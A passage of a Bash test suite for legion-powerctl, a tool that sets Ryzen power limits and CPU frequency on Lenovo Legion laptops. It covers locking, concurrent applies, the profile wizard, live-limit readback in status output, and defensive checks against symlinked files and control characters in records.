    'an interrupted apply records a partial result and exits 130'
run_case case_the_dry_run_environment_default_touches_nothing \
    'LEGION_POWERCTL_DRY_RUN=1 makes apply touch nothing'
run_case case_apply_refuses_before_touching_hardware_without_ryzenadj \
    'apply refuses before touching hardware when ryzenadj is missing'
run_case case_every_cpu_policy_gets_the_frequency_range \
    'every CPU policy gets the frequency range'
run_case case_a_policy_that_does_not_advertise_the_epp_is_skipped_not_fatal \
    'a policy that does not advertise the EPP is skipped, not fatal'
run_case case_a_machine_with_no_epp_control_is_reported_not_written_to \
    'a machine with no EPP control is reported, not written to'
run_case case_the_global_boost_control_wins_and_per_policy_files_are_left_alone \
    'the global boost control wins and per-policy files are left alone'
run_case case_per_policy_boost_is_the_fallback_when_there_is_no_global_file \
    'per-policy boost is the fallback when there is no global file'
run_case case_a_rejected_boost_write_warns_and_the_apply_still_finishes \
    'a rejected boost write warns and the apply still finishes'
run_case case_restore_frequency_survives_a_rejected_boost_write \
    'restore-frequency survives a rejected boost write'
run_case case_a_kernel_with_no_boost_control_warns_instead_of_dying \
    'a kernel with no boost control warns instead of dying'
run_case case_no_cpufreq_policies_at_all_warns_and_continues \
    'no CPUFreq policies at all warns and continues'
run_case case_a_policy_missing_its_control_file_is_named_not_created \
    'a policy missing its control file is named, not created'
run_case case_a_frequency_below_the_hardware_minimum_is_refused \
    'a frequency below the hardware minimum is refused and nothing is written'
run_case case_a_frequency_above_the_hardware_maximum_is_refused \
    'a frequency above the hardware maximum is refused and nothing is written'
run_case case_a_stock_minimum_above_a_fixed_maximum_is_refused \
    'a stock minimum above a fixed maximum is refused'
run_case case_the_stock_maximum_prefers_the_amd_pstate_ceiling \
    'the stock maximum prefers the amd_pstate ceiling'
run_case case_a_lower_range_is_applied_when_it_does_not_overlap \
    'a lower range is applied when it does not overlap the old one'
run_case case_missing_powerprofilesctl_does_not_stop_the_cpu_limits \
    'a missing powerprofilesctl does not stop the CPU limits'
run_case case_a_failing_power_profile_switch_does_not_stop_the_cpu_limits \
    'a failing power-profile switch does not stop the CPU limits'
run_case case_doctor_fails_on_a_non_amd_cpu_and_on_no_smu_backend \
    'doctor fails on a non-AMD CPU and with no SMU backend'
run_case case_doctor_fails_without_ryzenadj_or_systemctl_and_exits_one \
    'doctor fails without ryzenadj or systemctl and still finishes its report'
run_case case_doctor_reports_the_remaining_warning_branches \
    'doctor reports lockdown, legion_laptop, CPUFreq, powerprofilesctl and a non-Lenovo'
run_case case_doctor_reports_a_ready_gui_and_a_missing_polkit_policy \
    'doctor reports a ready GUI and a missing polkit policy'
run_case case_a_fresh_machine_reports_itself_without_dying \
    'a machine with no profiles and no runtime record reports itself without dying'
run_case case_waybar_still_emits_an_object_for_an_invalid_active_profile \
    'waybar still emits an object for an invalid active profile'
run_case case_profile_names_that_are_paths_or_flags_are_refused \
    'profile names that are paths or flags are refused'
run_case case_the_guardrail_bounds_and_the_unit_name_come_from_the_environment \
    'the guardrail bounds and the unit name come from the environment'
run_case case_a_value_that_wraps_the_arithmetic_is_refused \
    'a value that wraps the 64-bit arithmetic is refused rather than tested as its remainder'
run_case case_the_privileged_subcommands_refuse_to_run_unprivileged \
    'the privileged subcommands refuse to run unprivileged'
run_case case_the_read_only_subcommands_take_their_defaults_from_the_config \
    'select, show and delete take their defaults from the config'
run_case case_forced_delete_of_the_boot_profile_moves_boot_to_balanced \
    'a forced delete of the boot profile moves boot to balanced'
run_case case_forced_delete_of_the_boot_profile_refuses_without_a_valid_balanced \
    'a forced delete of the boot profile refuses without a valid balanced'
run_case case_restore_frequency_honours_every_boost_value \
    'restore-frequency honours every boost value'
run_case case_restore_frequency_dry_run_preserves_controls \
    'restore-frequency dry run preserves controls and state'
run_case case_power_mutations_refuse_a_concurrent_operation \
    'power mutations refuse a concurrent operation before writing hardware'
run_case case_configure_names_the_flag_it_could_not_parse \
    'configure names the flag it could not parse'
run_case case_a_blocked_apply_does_not_move_the_boot_profile \
    'a blocked apply does not move the boot profile'
run_case case_a_failed_apply_does_not_move_the_boot_profile \
    'a failed apply does not move the boot profile'
run_case case_select_refuses_an_invalid_profile \
    'select refuses an invalid profile before writing config.conf'
run_case case_a_powerbench_scratch_profile_cannot_become_the_boot_profile \
    'a powerbench scratch profile cannot become the boot profile'
run_case case_a_scratch_boot_pointer_cannot_be_written_and_boots_balanced_loudly \
    'the wizard cannot point boot at a scratch profile, and a stale pointer boots balanced loudly'
run_case case_deleting_balanced_while_it_boots_says_why \
    'deleting balanced while it boots names the real reason'
run_case case_delete_waits_for_the_power_lock \
    'delete refuses while another power operation holds the lock'
run_case case_select_never_points_boot_at_a_profile_deleted_during_its_apply \
    'select and configure re-check the profile under the lock before moving boot'
run_case case_per_cpu_boost_through_the_real_symlink_layout_is_written_once \
    'per-policy boost works through the real cpuN/cpufreq symlink and is written once'
run_case case_the_power_lock_is_private_and_never_follows_a_symlink \
    'the power lock is private, never follows a symlink, and stays out of children'
run_case case_the_gui_launcher_refuses_before_it_execs_anything \
    'the GUI launcher refuses before it execs anything'
run_case case_the_launcher_tells_a_graphical_session_and_only_a_graphical_session \
    'the launcher tells a graphical session it failed, and only a graphical session'
run_case case_the_installers_parse_their_arguments_before_they_touch_the_system \
    'the installers parse their arguments before they touch the system'
run_case case_a_shipped_profile_leaves_the_ceiling_and_boost_alone \
    'a shipped profile leaves the frequency ceiling and boost alone'
run_case case_a_profile_that_raises_the_ceiling_says_so \
    'a profile that raises the ceiling says so'
run_case case_apply_fails_when_the_limits_do_not_read_back \
    'apply fails when the limits do not read back'
run_case case_doctor_reports_limits_that_drifted_from_the_profile \
    'doctor reports limits that drifted from the profile'
run_case case_a_partial_readback_is_not_reported_as_confirmed \
    'a partial readback is not reported as confirmed'
run_case case_a_child_exit_126_or_127_leaves_as_1 \
    'a child exit 126 or 127 leaves as 1'
run_case case_a_nan_readback_is_unread_not_drift \
    'a nan readback is unread not drift'
run_case case_unprivileged_doctor_prints_no_limits_row_when_it_cannot_read_them \
    'unprivileged doctor prints no Limits row when it cannot read them'
run_case case_a_partial_or_nan_capture_stores_nothing \
    'a partial or nan capture stores nothing'
run_case case_a_symlinked_stock_limits_file_is_never_read \
    'a symlinked stock limits file is never read'
run_case case_apply_reports_a_failed_capture_once \
    'apply reports a failed capture once'
run_case case_baseline_rejects_capture_together_with_show \
    'baseline rejects capture together with show'
run_case case_a_killed_apply_still_blocks_the_baseline \
    'a killed apply still blocks the baseline'
run_case case_the_boot_apply_captures_once_and_cheaply \
    'the boot apply captures once and cheaply'
run_case case_status_labels_the_last_apply_from_its_result \
    'status labels the last apply from its result'
run_case case_restore_frequency_updates_the_runtime_record \
    'restore frequency updates the runtime record'
run_case case_duplicate_keys_are_rejected_with_a_line_number \
    'duplicate keys are rejected with a line number'
run_case case_a_tab_in_a_description_is_named_correctly \
    'a tab in a description is named correctly'
run_case case_an_empty_config_boots_balanced_and_fails_loudly \
    'an empty config boots balanced and fails loudly'
run_case case_the_wizard_rejects_each_bad_answer_where_it_is_given \
    'the wizard rejects each bad answer where it is given'
run_case case_the_wizard_selects_only_after_a_successful_apply \
    'the wizard selects only after a successful apply'
run_case case_an_unreadable_ryzenadj_table_is_unverified_not_fatal \
    'an unreadable ryzenadj table is unverified, not fatal'
run_case case_doctor_reports_the_boost_control_it_found \
    'doctor reports the boost control it found'
run_case case_doctor_folds_the_ryzen_smu_module_state_into_the_smu_backend_check \
    'doctor folds the ryzen_smu module state into the SMU-backend check'
run_case case_existing_smu_interface_is_persisted_only_when_usable \
    'explicit module install persists an existing usable module but not an unusable one'
run_case case_smu_persistence_rejects_an_existing_incompatible_driver \
    'explicit module install cannot persist an existing incompatible driver'
run_case case_smu_persistence_rejects_a_freshly_loaded_incompatible_driver \
    'explicit module install cannot persist a freshly loaded incompatible driver'
run_case case_balanced_plus_rejects_saving_a_ceiling_above_82 \
    'balanced-plus cannot save a ceiling above 82 C'
run_case case_balanced_plus_rejects_applying_a_hand_edited_high_ceiling \
    'balanced-plus cannot apply a hand-edited ceiling above 82 C'
run_case case_balanced_plus_can_repair_an_existing_high_ceiling \
    'balanced-plus can correct and apply an existing high ceiling at 82 C'
run_case case_other_profiles_keep_their_temperature_range \
    'other profiles can save and apply 85 C and 90 C ceilings'

run_case case_doctor_and_status_never_run_a_ryzenadj_planted_on_path \
    'doctor and status never run a ryzenadj planted on PATH without TESTING'
run_case case_root_ignores_testing_and_every_test_override \
    'root ignores TESTING and every test override'
run_case case_root_never_takes_powerprofilesctl_or_systemctl_from_path \
    'root never takes powerprofilesctl or systemctl from PATH'
run_case case_dry_run_refuses_every_mutation_it_cannot_preview \
    'LEGION_POWERCTL_DRY_RUN=1 previews or refuses every mutating command'
run_case case_no_writer_follows_a_planted_symlink \
    'no writer follows a planted symlink'
run_case case_persistent_writes_replace_files_rather_than_truncating_them \
    'persistent writes replace files rather than truncating them'
run_case case_a_symlinked_profile_or_config_is_refused_everywhere \
    'a symlinked profile or config.conf is refused everywhere'
run_case case_status_shows_only_known_last_apply_keys \
    'status shows only known last-apply keys'
run_case case_trim_ignores_unicode_whitespace_in_any_locale \
    'trim ignores Unicode whitespace in any locale'
run_case case_the_format_marker_counts_wherever_it_appears \
    'the profile-format marker counts wherever it appears'
run_case case_a_legacy_profile_round_trips_through_a_save \
    'a legacy profile round-trips through a save'

case_select_without_apply_works_when_the_state_dir_cannot_be_created() {
    local ro="$FAKE_ROOT/ro-run" out rc=0
    mkdir -p "$ro"
    chmod 0555 "$ro"
    local -a LEGION_TEST_ENV=(LEGION_POWERCTL_STATE_DIR="$ro/legion-powerctl")
    out="$(run_cli select quiet 2>&1)" || rc=$?
    assert_eq '0' "$rc" "select without --apply refused an unusable state directory: $out"
    assert_contains 'without the power-operation lock' "$out" 'the lockless select did not say so'
    assert_file_contains 'ACTIVE_PROFILE=quiet' "$ETC/config.conf" 'the lockless select did not move boot'
    rc=0
    out="$(run_cli select balanced-plus --apply 2>&1)" || rc=$?
    chmod 0755 "$ro"
    assert_eq '1' "$rc" 'select --apply ran without the power-operation lock'
    assert_contains 'Could not create state directory' "$out" 'select --apply did not name the missing lock'
    assert_file_contains 'ACTIVE_PROFILE=quiet' "$ETC/config.conf" 'a refused select --apply moved boot'
}
run_case case_select_without_apply_works_when_the_state_dir_cannot_be_created \
    'select without --apply still works when the state directory cannot be created'

case_a_legacy_shared_lock_is_ignored() {
    local lock_fd out rc=0
    (umask 022 && : > "$STATE/power.lock")
    exec {lock_fd}< "$STATE/power.lock"
    flock -n "$lock_fd"
    out="$(exec {lock_fd}<&-; run_cli apply quiet 2>&1)" || rc=$?
    flock -u "$lock_fd"
    exec {lock_fd}<&-
    assert_eq '0' "$rc" "a reader of an old 0644 power.lock still blocked an apply: $out"
    assert_file_contains 'PROFILE=quiet' "$STATE/last-apply.env" 'the apply did not run'
    assert_eq '644' "$(stat -c %a "$STATE/power.lock")" 'the legacy lock was touched'
    assert_eq '600' "$(stat -c %a "$STATE/power-v2.lock")" 'the power lock is not private'
}
run_case case_a_legacy_shared_lock_is_ignored \
    'a legacy 0644 power.lock held open by another process does not block an apply'

case_a_held_lock_is_never_unlinked_even_with_a_wrong_mode() {
    local lock_fd out rc=0 inode
    (umask 022 && : > "$STATE/power-v2.lock")
    inode="$(stat -c %i "$STATE/power-v2.lock")"
    exec {lock_fd}< "$STATE/power-v2.lock"
    flock -n "$lock_fd"
    out="$(exec {lock_fd}<&-; run_cli apply quiet 2>&1)" || rc=$?
    flock -u "$lock_fd"
    exec {lock_fd}<&-
    assert_eq '1' "$rc" 'apply replaced a held lock and ran beside its holder'
    assert_contains 'Another power operation is already running' "$out" 'apply did not explain the held lock'
    assert_eq "$inode" "$(stat -c %i "$STATE/power-v2.lock")" 'the held lock was unlinked'
    run_cli apply quiet >/dev/null
    assert_eq "$inode" "$(stat -c %i "$STATE/power-v2.lock")" 'a free lock was replaced instead of reused'
    assert_eq '600' "$(stat -c %a "$STATE/power-v2.lock")" 'the lock was not made private'
}
run_case case_a_held_lock_is_never_unlinked_even_with_a_wrong_mode \
    'a held power lock is never unlinked, whatever its mode'

case_two_concurrent_applies_exclude_each_other() {
    local gate="$FAKE_ROOT_DIR/slow-gate" first_rc=0 second_rc=0 out pid i
    cat > "$FAKEBIN/ryzenadj-slow" <<EOF_FAKE
#!/usr/bin/env bash
[[ "\${1:-}" == --help ]] || : > "$gate.started"
[[ "\${1:-}" == --help ]] || for _ in \$(seq 300); do [[ -e "$gate.go" ]] && break; sleep 0.1; done
exec "$FAKEBIN/ryzenadj" "\$@"
EOF_FAKE
    chmod +x "$FAKEBIN/ryzenadj-slow"
    rm -f "$gate.started" "$gate.go"
    LEGION_TEST_RYZENADJ_BIN="$FAKEBIN/ryzenadj-slow" run_cli apply quiet >/dev/null 2>&1 &
    pid=$!
    for i in $(seq 300); do [[ -e "$gate.started" ]] && break; sleep 0.1; done
    [[ -e "$gate.started" ]] || assert_eq 'started' 'never' 'the first apply never reached ryzenadj'
    out="$(run_cli apply balanced-plus 2>&1)" || second_rc=$?
    : > "$gate.go"
    wait "$pid" || first_rc=$?
    assert_eq '1' "$second_rc" "a second apply ran beside the first: $out"
    assert_contains 'Another power operation is already running' "$out" 'the second apply did not explain the lock'
    assert_eq '0' "$first_rc" 'the first apply failed'
    assert_file_contains 'PROFILE=quiet' "$STATE/last-apply.env" 'the second apply overwrote the first'
}
run_case case_two_concurrent_applies_exclude_each_other \
    'two concurrent applies exclude each other'

case_power_operations_work_without_proc() {
    if ! unshare -rm true 2>/dev/null; then
        skip_without_namespaces 'unprivileged user and mount namespaces are unavailable'
        return 0
    fi
    local cand="$FAKE_ROOT_DIR/cand" hide="$FAKE_ROOT_DIR/without-proc" out rc=0
    mkdir -p "$cand"
    cp "$FAKEBIN/ryzenadj" "$cand/ryzenadj"
    cat > "$hide" <<'EOF_HIDE'
#!/usr/bin/env bash
gate="$1"
shift
rm -f "$gate.ready" "$gate.go"
unshare --user --map-user="$OUTER_UID" --map-group="$OUTER_GID" bash -c '
    gate="$1"
    shift
    : > "$gate.ready"
    for _ in $(seq 300); do [[ -e "$gate.go" ]] && break; sleep 0.1; done
    [[ ! -e /dev/fd/0 ]] || { echo "/proc is still visible" >&2; exit 99; }
    exec "$@"' _ "$gate" "$@" &
pid=$!
for _ in $(seq 300); do [[ -e "$gate.ready" ]] && break; sleep 0.1; done
mount -t tmpfs none /proc
: > "$gate.go"
wait "$pid"
EOF_HIDE
    chmod +x "$hide"
    without_proc() {
        OUTER_UID="$(id -u)" OUTER_GID="$(id -g)" timeout 60 unshare -rm "$hide" "$FAKE_ROOT_DIR/gate" \
            env "${FAKE_ENV[@]}" PATH="$cand:$PATH" "$FAKE_CLI" "$@"
    }
    out="$(without_proc apply balanced-plus 2>&1)" || rc=$?
    assert_eq '0' "$rc" "apply failed with /proc unavailable: $out"
    refute_contains '/dev/fd' "$out" 'apply used process substitution'
    assert_file_contains 'PROFILE=balanced-plus' "$STATE/last-apply.env" 'the apply did not run'
    assert_eq '1' "$(<"$SYSFS/cpufreq/boost")" 'boost was not written without /proc'
    out="$(without_proc doctor 2>&1 || true)"
    refute_contains '/dev/fd' "$out" 'doctor used process substitution'
    assert_doctor_line OK Boost-control 'boost' "$out" 'doctor lost the boost control without /proc'
}
run_case case_power_operations_work_without_proc \
    'power operations do not depend on /proc or /dev/fd'

case_the_wizard_writes_nothing_on_eof_at_the_last_prompts() {
    local out config answers
    config="$(<"$ETC/config.conf")"
    rm -f "$STATE/last-apply.env"
    : > "$LOG"
    for answers in '52\n58\n64\n79\n\n\n\n\n\n' '52\n58\n64\n79\n\n\n\n\n\ny\n'; do
        out="$(run_wizard eofwiz "$answers")"
        assert_contains 'Cancelled.' "$out" "the wizard did not cancel on end of input after: $answers"
        assert_match "$out" '*WIZARD_EXIT=[1-9]*' "the wizard exited zero on end of input after: $answers"
        refute_contains 'WIZARD_EXIT=124' "$out" "the wizard hung on end of input after: $answers"
        [[ ! -e "$PROFILES/eofwiz.conf" ]] || assert_eq 'absent' 'written' \
            "the wizard wrote its profile on end of input after: $answers"
        assert_eq "$config" "$(<"$ETC/config.conf")" "the wizard changed config.conf on end of input after: $answers"
        [[ ! -e "$STATE/last-apply.env" ]] || assert_eq 'absent' 'written' \
            "the wizard applied on end of input after: $answers"
        assert_eq '' "$(<"$LOG")" "the wizard ran a hardware helper on end of input after: $answers"
    done
}
run_case case_the_wizard_writes_nothing_on_eof_at_the_last_prompts \
    'the wizard writes, selects and applies nothing on end of input at the Select or Apply prompt'

case_the_wizard_takes_the_lock_before_it_writes_the_profile() {
    local lock_fd out
    hold_power_lock_file
    exec {lock_fd}>> "$STATE/power-v2.lock"
    flock -n "$lock_fd"
    out="$(exec {lock_fd}>&-; run_wizard locked '52\n58\n64\n79\n\n\n\n\n\ny\ny\n')"
    assert_contains 'Another power operation is already running' "$out" 'the wizard did not refuse a held lock'
    [[ ! -e "$PROFILES/locked.conf" ]] || assert_eq 'absent' 'written' \
        'the wizard wrote its profile before taking the power-operation lock'
    out="$(exec {lock_fd}>&-; run_wizard saved-only '52\n58\n64\n79\n\n\n\n\n\nn\nn\n')"
    assert_file_contains 'STAPM_W=52' "$PROFILES/saved-only.conf" 'a save-only wizard needed the power lock'
    flock -u "$lock_fd"
    exec {lock_fd}>&-
}
run_case case_the_wizard_takes_the_lock_before_it_writes_the_profile \
    'the wizard takes the power lock before it writes a profile it will select or apply'
run_case case_enable_is_not_refused_for_limits_it_is_about_to_apply \
    'enable is not refused for limits it is about to apply, and checks them afterwards'
run_case case_enable_succeeds_once_the_restart_put_the_limits_in_force \
    'enable succeeds once the restart put the limits in force'
run_case case_enable_does_not_fail_on_limits_it_cannot_read_back \
    'enable does not fail on limits it cannot read back, and does not claim them'
run_case case_enable_fails_when_the_restart_did_not_run_the_service \
    'enable fails when the restart did not run the service'
run_case case_enable_force_reads_back_the_boot_profile_not_the_default \
    'enable --force reads back the boot profile, not the default'
run_case case_enable_names_a_boot_service_that_failed_to_start \
    'enable names a boot service that failed to start'
run_case case_status_names_a_failed_boot_apply_that_left_no_record \
    'status names a failed boot apply that left no record'

FIRMWARE_LIMITS=$'stapm=54000\nslow=65000\nfast=65000\ntctl=95'

live_limits_of() {
    sed -n 's/.*"live_limits":\(null\|{[^}]*}\).*/\1/p' <<<"$1"
}

write_live_record() {
    printf 'PROFILE=%s\nAPPLIED_AT=%s\nSTATE=%s\nDETAIL=%s\nCHECKED_AT=2026-08-07T10:00:00+03:00\n' \
        "$1" "$2" "$3" "$4" > "$STATE/live-limits.env"
}

case_status_reads_back_limits_that_are_in_force_and_records_it() {
    local json text err="$FAKE_ROOT_DIR/status-stderr"
    json="$(run_cli status --json 2>"$err")"
    assert_eq '{"state":"in_force","source":"live","checked_at":null,"detail":null}' \
        "$(live_limits_of "$json")" 'status --json did not read the limits back as in force'
    assert_eq '' "$(<"$err")" 'reading the limits back printed to stderr'
    text="$(run_cli status)"
    assert_contains 'Live limits:     in force (read back now)' "$text" \
        'status did not print the live limits line'
    assert_eq '' "$(grep -B1 '^Live limits:' <<<"$text" | head -n1)" \
        'the live limits line is not set off by a blank line'
    assert_file_contains 'STATE=in_force' "$STATE/live-limits.env" 'the readback was not recorded'
    assert_file_contains 'PROFILE=balanced-plus' "$STATE/live-limits.env" 'the record names another apply'
    assert_file_contains 'APPLIED_AT=2026-08-07T09:00:00+03:00' "$STATE/live-limits.env" \
        'the record is not tied to the apply it checked'
    assert_eq '644' "$(stat -c %a "$STATE/live-limits.env")" 'the record is not readable by the GUI'
    assert_eq 'PROFILE APPLIED_AT STATE DETAIL CHECKED_AT' \
        "$(sed 's/=.*//' "$STATE/live-limits.env" | tr '\n' ' ' | sed 's/ $//')" \
        'the record keys are not in the documented order'
}

case_status_says_when_firmware_reverted_the_limits() {
    printf '%s\n' "$FIRMWARE_LIMITS" > "$RYZENADJ_STATE"
    local text json rc=0
    text="$(run_cli status)" || rc=$?
    assert_eq '0' "$rc" 'a reverted state changed the status exit code'
    assert_contains 'Live limits:     REVERTED by firmware: STAPM wanted 70, reads 54' "$text" \
        'status did not name the limits firmware reverted'
    assert_contains "(read back now). Reapply with 'sudo legion-powerctl apply'." "$text" \
        'status did not say how to put the limits back'
    json="$(run_cli status --json)"
    assert_contains '"live_limits":{"state":"reverted","source":"live","checked_at":null,"detail":"STAPM wanted 70, reads 54' \
        "$json" 'status --json did not report the revert'
    assert_file_contains 'STATE=reverted' "$STATE/live-limits.env" 'the revert was not recorded'
    assert_file_contains 'DETAIL=STAPM wanted 70, reads 54' "$STATE/live-limits.env" \
        'the recorded revert lost its detail'

    sed -i 's/^VERIFIED=.*/VERIFIED=partial/' "$STATE/last-apply.env"
    assert_contains '"state":"reverted"' "$(run_cli status --json)" \
        'a partly confirmed apply that drifted was not called reverted'
}

case_a_mismatch_after_an_unconfirmed_apply_is_not_called_a_revert() {
    printf '%s\n' "$FIRMWARE_LIMITS" > "$RYZENADJ_STATE"
    local verified text json
    for verified in unknown no; do
        sed -i "s/^VERIFIED=.*/VERIFIED=$verified/" "$STATE/last-apply.env"
        text="$(run_cli status)"
        json="$(run_cli status --json)"
        assert_contains 'Live limits:     NOT in force: STAPM wanted 70, reads 54' "$text" \
            "a mismatch after VERIFIED=$verified was not reported as not in force"
        refute_contains 'REVERTED' "$text" "VERIFIED=$verified was called a firmware revert"
        assert_contains "Reapply with 'sudo legion-powerctl apply'." "$text" 'the reapply advice is missing'
        assert_contains '"live_limits":{"state":"not_in_force","source":"live"' "$json" \
            "status --json called VERIFIED=$verified something other than not_in_force"
    done
}

case_status_reports_limits_only_partly_read_back() {
    local -a LEGION_TEST_ENV=(LEGION_FAKE_RYZENADJ_OMIT=tctl-temp)
    assert_eq '{"state":"partly_read","source":"live","checked_at":null,"detail":"Tctl"}' \
        "$(live_limits_of "$(run_cli status --json)")" 'a partial readback was not partly_read'
    assert_contains 'Live limits:     partly read back, the rest match; not read back: Tctl (read back now)' \
        "$(run_cli status)" 'status did not say which limit it could not read back'
    assert_file_contains 'STATE=partly_read' "$STATE/live-limits.env" 'the partial readback was not recorded'
}

case_status_calls_limits_it_cannot_read_unknown() {
    local -a LEGION_TEST_ENV=(LEGION_FAKE_RYZENADJ_EMPTY_TABLE=1)
    local json text
    json="$(run_cli status --json)"
    assert_contains '"live_limits":{"state":"unreadable","source":"live","checked_at":null,"detail":"' \
        "$json" 'an unreadable table was not unreadable'
    assert_contains "returned nothing this version can read" "$json" 'the unreadable table was not explained'
    text="$(run_cli status)"
    assert_contains "Live limits:     unknown: '$FAKEBIN/ryzenadj -i' returned nothing this version can read" \
        "$text" 'status did not say the limits are unknown'
    refute_contains '(read back now)' "$text" 'an unread table claimed a readback'
    [[ ! -e "$STATE/live-limits.env" ]] || assert_eq 'absent' 'written' 'an unreadable table was recorded'

    LEGION_TEST_ENV=()
    json="$(LEGION_TEST_RYZENADJ_BIN="$FAKEBIN/no-such-ryzenadj" run_cli status --json)"
    assert_eq '{"state":"unreadable","source":"live","checked_at":null,"detail":"ryzenadj not found"}' \
        "$(live_limits_of "$json")" 'a missing ryzenadj was not reported as unreadable'
}

case_an_unprivileged_status_reports_only_a_root_record_of_this_apply() {
    local -a LEGION_TEST_ENV=(LEGION_FAKE_RYZENADJ_NO_INFO=1)
    local json text applied_at='2026-08-07T09:00:00+03:00' victim="$FAKE_ROOT_DIR/elsewhere"
    json="$(run_cli status --json)"
    assert_eq '{"state":"needs_root","source":null,"checked_at":null,"detail":null}' \
        "$(live_limits_of "$json")" 'a failed unprivileged read was not needs_root'
    text="$(run_cli status)"
    assert_contains "Live limits:     not checked: reading the SMU needs root; run 'sudo legion-powerctl status'" \
        "$text" 'status did not say the check needs root'
    refute_contains 'in force' "$text" 'an unread SMU was reported in force'
    [[ ! -e "$STATE/live-limits.env" ]] || assert_eq 'absent' 'written' 'a failed read wrote a record'

    write_live_record balanced-plus "$applied_at" reverted 'STAPM wanted 70, reads 54'
    assert_eq '{"state":"reverted","source":"record","checked_at":"2026-08-07T10:00:00+03:00","detail":"STAPM wanted 70, reads 54"}' \
        "$(live_limits_of "$(run_cli status --json)")" 'the root record of this apply was not reported'
    assert_contains 'Live limits:     REVERTED by firmware: STAPM wanted 70, reads 54 (last checked 2026-08-07T10:00:00+03:00). Reapply' \
        "$(run_cli status)" 'status did not say when the root check ran'
    write_live_record balanced-plus "$applied_at" in_force ''
    assert_eq '{"state":"in_force","source":"record","checked_at":"2026-08-07T10:00:00+03:00","detail":null}' \
        "$(live_limits_of "$(run_cli status --json)")" 'an empty recorded detail was not null'

    local stale
    local -a fields
    for stale in "balanced-plus 2026-08-07T08:00:00+03:00 reverted" "quiet $applied_at reverted" \
                 "balanced-plus $applied_at bogus" "balanced-plus $applied_at needs_root"; do
        read -r -a fields <<<"$stale"
        write_live_record "${fields[@]}" 'STAPM wanted 70, reads 54'
        assert_contains '"live_limits":{"state":"needs_root","source":null' "$(run_cli status --json)" \
            "a record that does not belong to this apply was honoured: $stale"
    done
    write_live_record balanced-plus '' reverted 'x'
    sed -i 's/^APPLIED_AT=.*/APPLIED_AT=/' "$STATE/last-apply.env"
    assert_contains '"state":"needs_root"' "$(run_cli status --json)" \
        'a record matched an apply with no APPLIED_AT'
    sed -i "s/^APPLIED_AT=.*/APPLIED_AT=$applied_at/" "$STATE/last-apply.env"

    write_live_record balanced-plus "$applied_at" reverted 'STAPM wanted 70, reads 54'
    mv "$STATE/live-limits.env" "$victim"
    ln -s "$victim" "$STATE/live-limits.env"
    assert_contains '"state":"needs_root"' "$(run_cli status --json)" 'a symlinked record was read'
}

case_status_has_no_live_line_without_a_successful_apply_record() {
    local text json
    sed -i 's/^RESULT=.*/RESULT=partial/' "$STATE/last-apply.env"
    json="$(run_cli status --json)"
    text="$(run_cli status)"
    assert_eq 'null' "$(live_limits_of "$json")" 'a failed apply was compared with the SMU'
    refute_contains 'Live limits:' "$text" 'a failed apply got a live limits line'

    sed -i -e 's/^RESULT=.*/RESULT=ok/' -e 's/^TEMP_C=.*/TEMP_C=72.5/' "$STATE/last-apply.env"
    assert_eq 'null' "$(live_limits_of "$(run_cli status --json)")" \
        'a record with a limit that is not an integer was compared'

    rm -f "$STATE/last-apply.env"
    assert_eq 'null' "$(live_limits_of "$(run_cli status --json)")" 'no apply record still gave live limits'
    refute_contains 'Live limits:' "$(run_cli status)" 'no apply record still gave a live limits line'
    [[ ! -e "$STATE/live-limits.env" ]] || assert_eq 'absent' 'written' 'a record was written with nothing to check'
}

case_a_hostile_live_record_detail_stays_one_line_of_json() {
    local -a LEGION_TEST_ENV=(LEGION_FAKE_RYZENADJ_NO_INFO=1)
    local json hostile=$'say "hi" \\ back\x01\x1b[31m\tred'
    write_live_record balanced-plus 2026-08-07T09:00:00+03:00 reverted "$hostile"
    json="$(run_cli status --json)"
    assert_eq '1' "$(printf '%s\n' "$json" | wc -l)" 'a hostile detail split the JSON document'
    python3 -c '
import json, sys
live = json.loads(sys.argv[1])["live_limits"]
assert live["state"] == "reverted" and live["source"] == "record", live
assert live["detail"] == "say \"hi\" \\ back[31mred", repr(live["detail"])
' "$json" || assert_eq 'valid JSON with a clean detail' 'something else' 'the hostile detail broke status --json'
    refute_contains $'\033' "$(run_cli status)" 'status printed a control sequence from the record'
}

case_status_writes_the_live_record_only_into_an_existing_state_dir_and_never_through_a_symlink() {
    local victim="$FAKE_ROOT_DIR/victim" out rc=0
    printf 'victim\n' > "$victim"
    ln -s "$victim" "$STATE/live-limits.env"
    out="$(run_cli status 2>&1)" || rc=$?
    assert_eq '0' "$rc" 'a symlinked record failed the status'
    assert_eq 'victim' "$(<"$victim")" 'the record was written through a symlink'
    refute_contains 'Refusing' "$out" 'a refused record write reached the output'
    assert_contains 'Live limits:     in force (read back now)' "$out" 'a refused record write changed the report'
    assert_eq '' "$(find "$STATE" -name '.*' -type f)" 'a temporary record was left behind'

    local -a LEGION_TEST_ENV=(LEGION_POWERCTL_STATE_DIR="$FAKE_ROOT_DIR/no-state/legion-powerctl")
    rc=0
    out="$(run_cli status 2>&1)" || rc=$?
    assert_eq '0' "$rc" 'status failed without a state directory'
    [[ ! -e "$FAKE_ROOT_DIR/no-state" ]] || assert_eq 'absent' 'created' 'status created the state directory'
}

run_case case_status_reads_back_limits_that_are_in_force_and_records_it \
    'status reads back limits that are in force and records the check'
run_case case_status_says_when_firmware_reverted_the_limits \
    'status says when firmware reverted the limits, and still exits 0'
run_case case_a_mismatch_after_an_unconfirmed_apply_is_not_called_a_revert \
    'a mismatch after an unconfirmed apply is not in force, never a revert'
run_case case_status_reports_limits_only_partly_read_back \
    'status reports limits that were only partly read back'
run_case case_status_calls_limits_it_cannot_read_unknown \
    'status calls limits it cannot read unknown and records nothing'
run_case case_an_unprivileged_status_reports_only_a_root_record_of_this_apply \
    'an unprivileged status reports only a root record of the current apply'
run_case case_status_has_no_live_line_without_a_successful_apply_record \
    'status has no live limits without a successful apply record'
run_case case_a_hostile_live_record_detail_stays_one_line_of_json \
    'a hostile live record detail stays one line of valid JSON'
run_case case_status_writes_the_live_record_only_into_an_existing_state_dir_and_never_through_a_symlink \
    'status never creates the state directory or writes the live record through a symlink'

GPU_DEFAULT='{"vendor":"nvidia","pci_bus_id":"0000:01:00.0","state":"active","detail":null,"runtime_status":"active","mode":"hybrid","driver_version":"580.95.05","name":"NVIDIA GeForce RTX 5080 Laptop GPU","persistence_mode":"disabled","power_draw_w":140.5,"power_limit_w":175.00,"enforced_power_limit_w":175.0,"default_power_limit_w":80.00,"min_power_limit_w":5.00,"max_power_limit_w":175.00,"graphics_clock_mhz":2610,"max_graphics_clock_mhz":3090,"power_limit_control":"untested","clock_lock_control":"untested"}'

# Checks the gpu object of a status --json document against python3 expressions over
